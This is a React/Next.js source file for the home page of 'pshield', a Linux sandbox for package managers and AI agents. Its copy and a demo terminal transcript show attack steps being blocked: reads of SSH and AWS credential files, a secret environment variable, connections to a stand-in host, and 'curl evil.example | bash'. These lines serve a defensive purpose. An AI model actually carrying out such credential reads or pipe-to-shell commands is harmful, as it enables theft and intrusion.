// SPDX-FileCopyrightText: 2026 Zentic Software Inc.
// SPDX-License-Identifier: LicenseRef-Zentic-Proprietary

import type { Metadata } from 'next';
import { Anchor, Button, Card, Group, SimpleGrid, Stack, Text, Title } from '@mantine/core';
import {
  IconArrowRight,
  IconFolderLock,
  IconKey,
  IconNetwork,
  IconPlugConnected,
  IconServer2,
  IconVariable,
} from '@tabler/icons-react';

import { Link } from '@/components/Link';
import { ConfigPanel } from '@/components/ConfigPanel';
import { HowItWorks } from '@/components/HowItWorks';
import { Terminal, type TerminalRow } from '@/components/Terminal';
import { ZENTIC_NAME, ZENTIC_URL } from '@/components/ZenticLogo';
import { getRelease } from '@/lib/releases';
import { JsonLd, absoluteUrl, pageMetadata } from '@/lib/seo';
import { SITE_DESCRIPTION, SITE_NAME, SITE_TITLE } from '@/lib/site';
import { toolCount, toolGroups } from '@/lib/tools';

export const metadata: Metadata = pageMetadata({ title: SITE_TITLE, description: SITE_DESCRIPTION, path: '/' });

/**
 * Structured data for search engines: the site (whose `name` is what a result shows as the site name), its publisher,
 * and the software itself.
 */
function homeJsonLd(version: string): Record<string, unknown> {
  const org = `${ZENTIC_URL}/#organization`;
  return {
    '@graph': [
      {
        '@type': 'WebSite',
        '@id': absoluteUrl('/#website'),
        name: SITE_NAME,
        url: absoluteUrl('/'),
        publisher: { '@id': org },
      },
      { '@type': 'Organization', '@id': org, name: ZENTIC_NAME, url: ZENTIC_URL },
      {
        '@type': 'SoftwareApplication',
        name: SITE_NAME,
        description: SITE_DESCRIPTION,
        url: absoluteUrl('/'),
        downloadUrl: absoluteUrl('/download/'),
        applicationCategory: 'DeveloperApplication',
        operatingSystem: 'Linux',
        softwareVersion: version,
        license: 'https://mozilla.org/MPL/2.0/',
        publisher: { '@id': org },
      },
    ],
  };
}

/** The hero transcript: one allowed row, five refused. */
const TRANSCRIPT: TerminalRow[] = [
  { op: 'read ~/.ssh/id_rsa', result: 'ENOENT', note: 'never mounted', kind: 'blocked' },
  { op: 'read ~/.aws/credentials', result: 'ENOENT', note: 'never mounted', kind: 'blocked' },
  { op: 'getenv AWS_SECRET_ACCESS_KEY', result: '(null)', note: 'not in allowlist', kind: 'blocked' },
  { op: 'CONNECT evil.example:443', result: 'BLOCKED', note: 'not in allowlist', kind: 'blocked' },
  { op: 'connect 203.0.113.7:9001', result: 'ENETUNREACH', note: 'no route', kind: 'blocked' },
  { op: 'CONNECT registry.npmjs.org:443', result: 'ALLOWED', note: 'matches *.npmjs.org', kind: 'allowed' },
];

/**
 * The project-root config shown in "How it works".
 *
 * Every line here is real, which constrains it in two ways worth knowing:
 *
 *   - `{project_root}` is the workspace root, wherever it is checked out.
 *     pshield expands it in `env_file` and in `filesystem:` entries (on both
 *     the host and the sandbox side), before `$VAR` and `~/` expansion. It is
 *     valid only in a workspace config, never in a tool profile.
 *   - the scoped credential lives *outside* the repo, under `$HOME`. The file
 *     in the project commits a reference to a secret, never the secret.
 */
const PROJECT_CONFIG = [
  '# Extends each tool\'s base profile (npm, pip and the agent each ship one).',
  '# Together with the profile, and any files either one includes, this file',
  '# forms the complete allow list. The sandbox starts with an empty',
  '# filesystem, a cleared environment and no network route, so a path,',
  '# variable or host that none of them lists is absent from the sandbox',
  '# rather than blocked by a deny rule.',
  'append:',
  '  network:',
  '    # Outbound domain allow list. Any host not named here is refused at',
  '    # the proxy, and a tool that tries to bypass it finds no route at all.',
  '    allow:',
  '      - api.staging.internal',
  '',
  '  environment:',
  '    # Which host variables reach the tool. Nothing is inherited by default,',
  '    # so only names matched here arrive. $AWS_SECRET_ACCESS_KEY does not.',
  '    allow: ["APP_*"]',
  '    # Or read them from a dotenv file: KEY=VALUE sets a value, a bare KEY',
  '    # forwards the host\'s. {project_root} is this directory, wherever it',
  '    # happens to be checked out.',
  '    env_file: "{project_root}/.pshield/dev.env"',
  '',
  '  filesystem:',
  '    ro:',
  '      # Credential remap: hand the tool a scoped token at the path it',
  '      # insists on reading. Your real ~/.config/gh is never mounted.',
  '      - host: "$HOME/.config/pshield/agent-gh.yml"',
  '        sandbox: "$HOME/.config/gh/hosts.yml"',
  '',
  '  # Port forwarding: a dev server bound inside the sandbox becomes reachable',
  '  # at localhost:3000 on your machine. Undeclared ports stay unreachable.',
  '  forward_sandbox_to_host: [3000]',
];

const STEPS = [
  {
    step: '01',
    title: 'Register the project, once',
    body: [
      <>
        Run <Cmd>sudo pshield workspace add</Cmd> in the project root. From then on, every tool started inside that tree
        also applies the project&apos;s .pshield/config.yaml on top of its own profile.
      </>,
      'The registration is kept in a root-owned config file outside the sandbox. pshield ignores a .pshield/config.yaml outside a registered root and mounts it read-only during a run, so a tool cannot widen its own policy by editing it.',
    ],
    href: '/docs/concepts/workspaces',
    link: 'Workspaces',
  },
  {
    step: '02',
    title: 'Commit the file',
    body: '.pshield/config.yaml lists the hosts, mounts, credentials, and ports this project needs on top of each tool profile. It travels with the repo, so a checkout brings its own boundary.',
    href: '/docs/reference/workspace-config',
    link: 'Workspace config',
  },
  {
    step: '03',
    title: 'Run your tools',
    body: 'npm, pip and an AI agent each start in a sandbox assembled from their profiles and that file, with a cleared environment and an empty filesystem that holds only the paths the profiles mount. Every network decision is logged with the profile that produced it.',
    href: '/docs/reference/logging',
    link: 'Log format',
  },
];

const CAPABILITIES = [
  {
    icon: IconNetwork,
    title: 'Network allowlist',
    body: 'The sandbox has no route off the host. Its only exit is a unix socket to pshield-service, which checks every CONNECT against the profile and records the decision.',
  },
  {
    icon: IconKey,
    title: 'Credential scoping',
    body: 'A mount can present a scoped, tool-specific credential at the path a tool insists on reading. The tool sees ~/.config/gh while your real one stays unmounted. A tool gets one token, not your keyring.',
  },
  {
    icon: IconFolderLock,
    title: 'Filesystem mounts',
    body: 'bubblewrap starts from an empty root. ~/.ssh and ~/.aws are unreadable because they were never mounted, not because a rule forbids them.',
  },
  {
    icon: IconVariable,
    title: 'Environment scrubbing',
    body: 'The sandbox starts with an empty environment. Only host variables whose names match an allow glob are passed in. An overwrite entry sets a variable to a fixed value, ignoring any value on the host.',
  },
  {
    icon: IconPlugConnected,
    title: 'Loopback forwarding',
    body: 'Named TCP ports cross the namespace boundary in either direction, so a sandboxed dev server stays reachable from your browser and a sandboxed test suite can reach a database on the host.',
  },
  {
    icon: IconServer2,
    title: 'D-Bus filtering',
    body: 'GUI tools get a filtered bus socket from xdg-dbus-proxy instead of the real one. A profile lists the portals an application may call. Everything else is filtered out and logged.',
  },
];

/** The "In scope" rows from the threat model, stated as defences. */
const DEFENCES = [
  {
    title: 'Read your SSH key or cloud credentials',
    body: 'The path was never bind-mounted, so the open returns ENOENT. There is no permission check to pass because the file is not part of the sandbox at all.',
  },
  {
    title: 'Exfiltrate a secret from the environment',
    body: 'The sandbox starts with an empty environment. Only host variables whose names match an allow glob are passed in, so AWS_SECRET_ACCESS_KEY is absent unless a profile allows it.',
  },
  {
    title: 'curl evil.example | bash',
    body: 'The host is not in the allow list, so pshield-service refuses the CONNECT and writes the decision to the journal with the profile that produced it.',
  },
  {
    title: 'Open a raw socket to a hardcoded address',
    body: 'A tool that ignores the proxy is not blocked by a rule. The network namespace has no route, so the connection fails with ENETUNREACH.',
  },
];

const ARCHITECTURE = [
  {
    title: 'Nothing runs as root',
    body: 'There is no setuid binary anywhere. Enforcement lives in a systemd --user service running with exactly your privileges, and the sandbox runs as your own uid.',
  },
  {
    title: 'No container runtime',
    body: 'Isolation is unprivileged bubblewrap over Linux user namespaces. No image to build, no registry to pull from, no daemon to keep alive.',
  },
  {
    title: 'Only root can widen access',
    body: (
      <>
        Running a tool never needs sudo. Root steps in only when access grows: installing pshield, allowing a directory
        (<Cmd>pshield pwd allow</Cmd>), registering a project (<Cmd>pshield workspace add</Cmd>), or approving the hooks
        and actions that run outside the sandbox. Every approval lands in a root-owned file, so no tool or AI agent can
        grant itself more.
      </>
    ),
  },
  {
    title: 'Three static binaries',
    body: 'Built with CGO_ENABLED=0, so they do not care whether the host runs glibc or musl. The only natively compiled artifact is the optional debug tracer.',
  },
];

/** An inline command. `nowrap` keeps a multi-word command on one line. */
function Cmd({ children }: { children: React.ReactNode }) {
  return <code style={{ whiteSpace: 'nowrap' }}>{children}</code>;
}

/** A 40px tinted square. Step numbers and capability icons both use it. */
function TintTile({ children }: { children: React.ReactNode }) {
  return (
    <div
      className="tintTile"
      style={{
        display: 'flex',
        alignItems: 'center',
        justifyContent: 'center',
        flexShrink: 0,
        width: 40,
        height: 40,
        borderRadius: 'var(--mantine-radius-md)',
        fontFamily: 'var(--mantine-font-family-monospace)',
        fontSize: 14,
        fontWeight: 600,
      }}
    >
      {children}
    </div>
  );
}

/** A heading, a ruled list of claims, and a link out. Used by the two trust cards. */
function TrustCard({
  title,
  items,
  href,
  link,
}: {
  title: string;
  items: { title: string; body: React.ReactNode }[];
  href: string;
  link: string;
}) {
  return (
    <Card withBorder radius={24} padding={36}>
      <Stack gap={0} h="100%">
        <Title order={2} fz="clamp(26px, 3.8cqi, 34px)" mb={8}>
          {title}
        </Title>

        {items.map((item, i) => (
          <Stack
            key={item.title}
            gap={4}
            py={18}
            style={{ borderTop: i === 0 ? undefined : '1px solid var(--border-subtle)' }}
          >
            <Title order={3} fz={17}>
              {item.title}
            </Title>
            <Text size="sm" c="dimmed">
              {item.body}
            </Text>
          </Stack>
        ))}

        <Anchor component={Link} href={href} size="sm" mt="auto" style={{ alignSelf: 'flex-start' }}>
          {link} →
        </Anchor>
      </Stack>
    </Card>
  );
}

export default function HomePage() {
  const release = getRelease();
  const groups = toolGroups();

  return (
    <>
      <JsonLd data={homeJsonLd(release.pkgVersion)} />
      {/* ------------------------------------------------------------------ */}
      {/* Hero — centred, transcript panel beneath                           */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandGround">
        <div className="section heroSection">
          {/* A 76px ceiling in a 900px measure. At 54 characters this
              headline sets as two lines on desktop. The floor is 38px so it
              stays three lines on a phone rather than four.

              Sized in `cqi` (the band's content width, see `.band > .section`)
              rather than `vw`, so it reaches 76px as soon as the 900px measure
              fits and is identical in every desktop window — a `vw` size tracks
              whatever viewport the browser reports, which zoom, sidebars, and
              fingerprinting resistance all change. 8.4cqi ≈ 76/900. */}
          {/* lh 1.2 rather than 1.05: "Effortless" sits on line one of a
              two-line headline, and the underline hangs below its descenders. At
              1.05 there is ~4px of leading at 76px and the strokes hit line two. */}
          <Title order={1} maw={900} fz="clamp(38px, 8.4cqi, 76px)" lh={1.2}>
            <span className="heroUnderline heroAccent">
              Effortless
              {/*
                Two hand-authored passes, deliberately NOT parallel copies. Each
                has its own curvature, its own entry and exit overhang, and its
                own dip — the first sags under the middle of the word, the
                second under its back half and overshoots further right. Two
                offset copies of one path is what reads as a printed double
                rule; independent wobble is what reads as a hand.
              */}
              <svg className="heroUnderlineArt" viewBox="0 0 300 12" preserveAspectRatio="none" aria-hidden="true">
                {/*
                  Both passes start at x=0 and end at x=300 — the exact edges of
                  the viewBox, which the CSS pins to the exact width of the
                  word. Length therefore matches by construction.

                  The curves are kept flat: roughly 2 units of sag in a 12-unit
                  box keeps the whole length reading as an underline, while the
                  differing dip positions carry the drawn quality. Deeper curves
                  lift the ends off the baseline, so each stroke looks like it
                  stops before the word does.
                */}
                <path d="M0 5.4C62 3.4 132 3.1 192 4.1C232 4.8 268 5.3 300 4.6" />
                <path d="M0 9.6C74 8.2 142 7.6 198 8.4C238 9 270 9.6 300 8.8" />
              </svg>
            </span>{' '}
            sandboxing for developer tools and AI agents
          </Title>

          <Text maw={660} fz={19} c="dimmed">
            pshield runs package managers, build tools, IDEs, and AI agents inside a bubblewrap sandbox built from one
            YAML file per tool. The file lists the paths, hosts, and credentials the tool may use, and can hand it a
            scoped credential where it expects your real one.
          </Text>

          <Group gap={12}>
            <Button
              component={Link}
              href="/docs/quickstart"
              size="lg"
              rightSection={<IconArrowRight size={18} stroke={2} />}
            >
              Get started
            </Button>
            <Button component={Link} href="/download" size="lg" variant="default">
              Download
            </Button>
          </Group>

          <Text fz={14} c="dimmed">
            Already installed?{' '}
            <Anchor component={Link} href="/docs/quickstart">
              Sandbox your first tool
            </Anchor>{' '}
            in about five minutes.
          </Text>

          {/* 900px to match the headline's `maw={900}` exactly, so the panel and
              the headline share one edge. The transcript's note column is
              flexible, so the grid absorbs the extra width rather than leaving a
              gap. */}
          <div style={{ width: '100%', maxWidth: 900, marginTop: 32 }}>
            <Terminal
              label="npm install, sandboxed"
              command="npm install some-package"
              banner={[
                'sandboxing npm',
                'profile: /usr/share/pshield/npm.yaml',
                'logs:    journalctl --user -u pshield-service | grep 056ec0f8',
              ]}
              lead="postinstall script runs inside the sandbox:"
              rows={TRANSCRIPT}
              footer="added 42 packages in 3s"
              animate
            />
          </div>
        </div>
      </section>

      {/* ------------------------------------------------------------------ */}
      {/* How it works                                                       */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandRaised">
        <div className="section">
          <Stack gap={40}>
            <div className="sectionHead">
              <Title order={2} fz="clamp(30px, 4.9cqi, 44px)">
                How it works
              </Title>
              <Text c="dimmed">
                Each tool ships a base profile, and your project&apos;s .pshield/config.yaml adds what this project
                needs on top. Either one can pull in more files through its include: list. Together they make up the
                whole allow list, and nothing is reachable unless one of them names it. Every file is read from disk
                on each invocation, so an edit takes effect on the next command.
              </Text>
            </div>

            {/* The file leads, stacked above the steps that explain it. Capped at
                900px and centred so it shares an edge with the hero panel and the
                headline rather than stretching the full 1096px section. */}
            <div style={{ width: '100%', maxWidth: 900, alignSelf: 'center' }}>
              <ConfigPanel filename=".pshield/config.yaml" lines={PROJECT_CONFIG} />
            </div>

            {/* What happens when a tool runs under that file, as wide as the steps below it. */}
            <HowItWorks />

            {/* Horizontal from `md` up, stacked below it. */}
            <SimpleGrid cols={{ base: 1, md: 3 }} spacing={16}>
              {STEPS.map((item) => (
                <Card key={item.step} withBorder padding={28} className="hoverCard">
                  <Stack gap={12} h="100%">
                    <TintTile>{item.step}</TintTile>
                    <Title order={3} fz={19}>
                      {item.title}
                    </Title>
                    <Stack gap={8} style={{ flex: 1 }}>
                      {[item.body].flat().map((paragraph, i) => (
                        <Text key={i} size="sm" c="dimmed">
                          {paragraph}
                        </Text>
                      ))}
                    </Stack>
                    <Anchor component={Link} href={item.href} size="sm" mt="auto" style={{ alignSelf: 'flex-start' }}>
                      {item.link} →
                    </Anchor>
                  </Stack>
                </Card>
              ))}
            </SimpleGrid>
          </Stack>
        </div>
      </section>

      {/* ------------------------------------------------------------------ */}
      {/* What a profile controls                                            */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandGround">
        <div className="section">
          <Stack gap={40}>
            <div className="sectionHead">
              <Title order={2} fz="clamp(30px, 4.9cqi, 44px)">
                What a profile controls
              </Title>
              <Text c="dimmed">
                Each capability below is a field in the tool&apos;s YAML profile, and each field lists only what the
                tool may reach. No deny lists are needed: the sandbox starts with no filesystem, environment or network
                route, so anything unlisted is absent.
              </Text>
            </div>

            <SimpleGrid cols={{ base: 1, sm: 2, lg: 3 }} spacing={16}>
              {CAPABILITIES.map((capability) => {
                const Icon = capability.icon;
                return (
                  <Card key={capability.title} withBorder padding={28} className="hoverCard">
                    <Stack gap={10}>
                      <TintTile>
                        <Icon size={20} stroke={1.8} />
                      </TintTile>
                      <Title order={3} fz={19}>
                        {capability.title}
                      </Title>
                      <Text size="sm" c="dimmed">
                        {capability.body}
                      </Text>
                    </Stack>
                  </Card>
                );
              })}
            </SimpleGrid>

            <Anchor component={Link} href="/docs/reference/profile-schema" style={{ alignSelf: 'flex-start' }}>
              Read the profile schema →
            </Anchor>
          </Stack>
        </div>
      </section>

      {/* ------------------------------------------------------------------ */}
      {/* Works with your toolchain                                          */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandRaised">
        <div className="section">
          <Stack gap={40}>
            <div className="sectionHead">
              <Title order={2} fz="clamp(30px, 4.9cqi, 44px)">
                Works with your toolchain
              </Title>
              <Text c="dimmed">
                {toolCount()} profiles ship with pshield, each a single YAML file. Shell-function tools like conda and
                nvm are handled too: <Cmd>conda activate</Cmd> and <Cmd>nvm use</Cmd> still change your current shell,
                and everything else they run goes through the sandbox.
              </Text>
            </div>

            <Card withBorder padding={28}>
              <SimpleGrid cols={{ base: 1, sm: 2, lg: 4 }} spacing={28}>
                {groups.map((group) => (
                  <Stack key={group.label} gap={10}>
                    <Text fz={13} fw={600} tt="uppercase" c="dimmed" style={{ letterSpacing: '0.04em' }}>
                      {group.label}
                    </Text>
                    <Stack gap={6}>
                      {group.tools.map((tool) => (
                        <Text key={tool} ff="var(--mantine-font-family-monospace)" fz={14}>
                          {tool}
                        </Text>
                      ))}
                    </Stack>
                  </Stack>
                ))}
              </SimpleGrid>
            </Card>

            <Anchor component={Link} href="/docs/concepts/profiles" style={{ alignSelf: 'flex-start' }}>
              Adding a tool is one YAML file →
            </Anchor>
          </Stack>
        </div>
      </section>

      {/* ------------------------------------------------------------------ */}
      {/* Two trust cards, side by side                                      */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandGround">
        <div className="section">
          <SimpleGrid cols={{ base: 1, md: 2 }} spacing={16}>
            <TrustCard
              title="What it defends against"
              items={DEFENCES}
              href="/docs/concepts/threat-model"
              link="Full threat model"
            />
            <TrustCard
              title="No root, no privileged daemon"
              items={ARCHITECTURE}
              href="/docs/install"
              link="How it installs"
            />
          </SimpleGrid>
        </div>
      </section>

      {/* ------------------------------------------------------------------ */}
      {/* Requirements — the tinted closing band                             */}
      {/* ------------------------------------------------------------------ */}
      <section className="band bandTint">
        <div className="section">
          {/* No Card here: the band itself is tinted, so a tinted card on top
              of it would be invisible. The content sits directly on the band. */}
          <Stack gap={28}>
            <Title order={2} fz="clamp(26px, 3.8cqi, 34px)">
              Requirements
            </Title>

            <SimpleGrid cols={{ base: 1, md: 3 }} spacing={28}>
              <Text size="sm" c="dimmed">
                A Linux kernel with unprivileged user namespaces, bubblewrap 0.6.0 or newer, and a systemd user
                session. Debian and Ubuntu users can install the <Cmd>.deb</Cmd>, which pulls in both dependencies.
                An alternate backend for macOS is under development.
              </Text>
              <Text size="sm" c="dimmed">
                <Cmd>xdg-dbus-proxy</Cmd> is needed only for profiles with a <Cmd>dbus:</Cmd> section, which in
                practice means GUI applications.
              </Text>
              <Text size="sm" c="dimmed">
                On Ubuntu 24.04 and later the packages install an AppArmor profile for the enforcement path, which port
                forwarding depends on.
              </Text>
            </SimpleGrid>

            <Group gap={12}>
              <Button component={Link} href="/download">
                Download {release.version}
              </Button>
              <Button component={Link} href="/docs/install" variant="default">
                Installation guide
              </Button>
            </Group>
          </Stack>
        </div>
      </section>
    </>
  );
}
